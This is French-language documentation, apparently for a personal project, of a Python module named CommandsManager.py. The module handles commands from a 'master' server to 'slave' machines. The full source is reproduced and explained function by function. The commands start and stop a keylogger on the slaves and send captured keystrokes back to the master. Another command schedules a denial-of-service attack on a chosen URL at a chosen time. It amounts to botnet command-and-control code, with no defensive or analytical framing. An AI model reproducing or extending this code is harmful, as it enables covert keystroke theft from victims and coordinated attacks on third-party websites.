## CommandsManager

Ce fichier regroupe toutes les fonctions et méthodes ayant un lien avec la gestion de commande

La totalité du fichier CommandsManager.py:

<details>

<summary>CommandsManager.py</summary>

```python
import datetime

import requests

import Common
from managers import LogManager, DOSManager, ConfigManager
from objects import Connection


# Checks if the command sent by the server is valid
def is_valid(msg):
    valid = True

    if not (msg.startswith('start log') or msg.startswith('stop log') or msg.startswith('send log')
            or msg.startswith('dos') or msg.startswith('reload')):
        print("Unknown command")
        valid = False

    return valid


# Check if the dos command is valid
def is_dos_input(msg):
    entry = msg.split(", ")
    valid = True

    if len(entry) < 1:
        print("please specify the target url")
        valid = False

    if len(entry) < 2:
        print("Please specify the datetime")
        valid = False

    try:
        requests.get(entry[0])
    except requests.exceptions.InvalidURL:
        print("Invalid URL")
        valid = False
    except:
        print("Unable to request url")

    try:
        datetime.datetime.strptime(entry[1], '%Y-%m-%d %H:%M')
    except:
        print("Please enter date time in the following format: <year>-<month>-<day> <hour>:<minute>")
        valid = False

    return valid


# Function used by the server to read commands handled by the master
def server_read_command(msg):
    if msg == 'dos':
        print("Please enter the target url and the datetime, separated by a comma:")
        print("<url>, <year>-<month>-<day> <hour>:<minute>")
        msg = str(input('*>'))

        while not is_dos_input(msg):
            msg = str(input('!>'))

        print("Sending dos informations:", ("dos " + msg))
        Connection.Connection.send_all("dos " + msg)

    elif msg == 'reload':
        ConfigManager.set_config()
        print("Configuration reloaded")


# Object used by slaves to read commands
class CommandReader(object):

    def __init__(self, server_socket, key_logger, com_manager):
        self.socket = server_socket
        self.key_logger = key_logger
        self.hostname, self.ip = LogManager.get_data()
        self.com_manager = com_manager

    def client_read_command(self, msg):
        if msg == 'start log':
            self.com_manager.send_message("Starting log")
            self.key_logger.start()
            LogManager.save_host_log(self.socket)

        elif msg == 'stop log':
            self.com_manager.send_message("Stopping log")
            self.key_logger.stop()

        elif msg.startswith('send log'):
            if len(msg.split()) > 2:
                if Common.is_int(msg.split()[2]):
                    self.com_manager.send_message("Sending logs...")
                    LogManager.send_key_log(self.com_manager, int(msg.split()[2]))

            else:
                self.com_manager.send_message("Sending logs...")
                LogManager.send_key_log(self.com_manager)

        elif msg.startswith('dos') and len(msg) > 3:
            DOSManager.register_dos(msg[4:])

```

</details>

***

### Fonctions

* ### is_valid(msg)

Le rôle de cette fonction est de vérifier que la commande entrée depuis le serveur (ou Master) est correcte, qu'elle existe. Elle est utilisée dans le fichier Master.py pour analyser ce que l'utilisateur tape au clavier

La fonction va simplement passer le paramètre 'msg' dans un gros if-statement pour vérifier si la commande est valide

Il est à noté qu'on ne vérifie pas l'exacte égalité de la chaine de caractère mais seulement si le début est valide. En effet, certaines commandes possèdent des arguments

<details>

<summary>is_valid</summary>

```python
def is_valid(msg):
    valid = True

    if not (msg.startswith('start log') or msg.startswith('stop log') or msg.startswith('send log')
            or msg.startswith('dos') or msg.startswith('reload')):
        print("Unknown command")
        valid = False

    return valid
```

</details>

* ### server_read_command(msg)

Une fois la commande vérifiée, elle est ensuite relue pour prendre action en fonction de celle-ci. Il n'y a que 2 commandes qui sont lues **et exécutées** par le serveur: dos et reload. Toutes les autres sont exécutées par les clients (Slaves)

Dans le cas de 'dos', des informations supplémentaires seront demandées à l'utilisateur (et vérifiées par la fonction is_dos_input)

```python
Connection.Connection.send_all("dos " + msg)
```

L'entrée validée est ensuite envoyée à tous les Slaves

```python
ConfigManager.set_config()
```

Dans le cas de la commande reload, les paramètres par défauts sont rechargés via le fichier ConfigManager.py

<details>

<summary>server_read_command</summary>

```python
def server_read_command(msg):
    if msg == 'dos':
        print("Please enter the target url and the datetime, separated by a comma:")
        print("<url>, <year>-<month>-<day> <hour>:<minute>")
        msg = str(input('*>'))

        while not is_dos_input(msg):
            msg = str(input('!>'))

        print("Sending dos informations:", ("dos " + msg))
        Connection.Connection.send_all("dos " + msg)

    elif msg == 'reload':
        ConfigManager.set_config()
        print("Configuration reloaded")
```

</details>

* ### is_dos_input(msg)

Cette fonction vérifie si ce qui a été tapé au clavier correspond bien au format nécessaire pour créer une requête de dos auprès des clients

Le message est séparé en deux via la virgule

```python
entry = msg.split(", ")
```

pour ensuite vérifié le contenu de chacune de ces parties

La première moitié, censé être l'url de la cible, est testé afin de confirmer son utilisabilité

```python
    try:
        requests.get(entry[0])
    except requests.exceptions.InvalidURL:
        print("Invalid URL")
        valid = False
    except:
        print("Unable to request url")
```

L'autre moitié est formaté en datetime selon le format année-mois-jour heure:minute pour s'assurer que la date est utilisable

```python
    try:
        datetime.datetime.strptime(entry[1], '%Y-%m-%d %H:%M')
    except:
        print("Please enter date time in the following format: <year>-<month>-<day> <hour>:<minute>")
        valid = False
```

<details>

<summary>is_dos_input</summary>

```python
def is_dos_input(msg):
    entry = msg.split(", ")
    valid = True

    if len(entry) < 1:
        print("please specify the target url")
        valid = False

    if len(entry) < 2:
        print("Please specify the datetime")
        valid = False

    try:
        requests.get(entry[0])
    except requests.exceptions.InvalidURL:
        print("Invalid URL")
        valid = False
    except:
        print("Unable to request url")

    try:
        datetime.datetime.strptime(entry[1], '%Y-%m-%d %H:%M')
    except:
        print("Please enter date time in the following format: <year>-<month>-<day> <hour>:<minute>")
        valid = False

    return valid
```

</details>

***

### Classe CommandReader

Cette classe sert d’interpréteur de commandes **pour les Slaves**. Etant donné qu'un certain nombres de choses étaient nécessaire à la lecture de ces commandes (comme le socket utilisé dans la connexion), j'ai trouvé plus simple de créer un objet où je pouvais enregistrer ces "choses" dans ses champs

### Champs

* socket, le socket de la connexion Slave-Master
* key_logger, le key_logger du Slave
* hostname, le nom d'hôte du Slave
* ip, l'adresse ip du Slave
* com_manager, le gestionnaire de communication Slave-Master du Slave

### Initialisation

L'initialisation ne fait rien de plus que de définir les champs

```python
    def __init__(self, server_socket, key_logger, com_manager):
        self.socket = server_socket
        self.key_logger = key_logger
        self.hostname, self.ip = LogManager.get_data()
        self.com_manager = com_manager
```

### Méthodes

* ### client_read_command(self, msg)

Cette méthode lit et exécute les commandes que la machine esclave reçoit. Le fonctionnement de cette méthode est très similaire à celui de la fonction server_read_command

On peut voir dans cette méthode le résultat de la simplification de pas mal de code via l'utilisation des objets créés:

```python
self.com_manager.send_message("Starting log")
```

Pour prévenir la machine maitre du démarrage du key_logger (pas besoin d'encoder le message, com_manager le fait pour moi)

```python
self.key_logger.start()
```

démarre le key logger. Beaucoup plus facile à lire/comprendre que de passer par les champs de key_logger

```python
LogManager.send_key_log(self.com_manager)
```

permet l'envoie des données du key_logger. Le CommunicationManager est évidemment nécessaire pour communiquer avec la machine maitre

```python
DOSManager.register_dos(msg[4:])
```

Cette ligne permet de programmer/enregistrer un nouveau DOS. le [4:] permet d'omettre le 'dos ' du message, qui n'est alors plus nécessaire pour le reste de l'exécution de la commande

<details>

<summary>client_read_command</summary>

```python
    def client_read_command(self, msg):
        if msg == 'start log':
            self.com_manager.send_message("Starting log")
            self.key_logger.start()
            LogManager.save_host_log(self.socket)

        elif msg == 'stop log':
            self.com_manager.send_message("Stopping log")
            self.key_logger.stop()

        elif msg.startswith('send log'):
            if len(msg.split()) > 2:
                if Common.is_int(msg.split()[2]):
                    self.com_manager.send_message("Sending logs...")
                    LogManager.send_key_log(self.com_manager, int(msg.split()[2]))

            else:
                self.com_manager.send_message("Sending logs...")
                LogManager.send_key_log(self.com_manager)

        elif msg.startswith('dos') and len(msg) > 3:
            DOSManager.register_dos(msg[4:])
```

</details>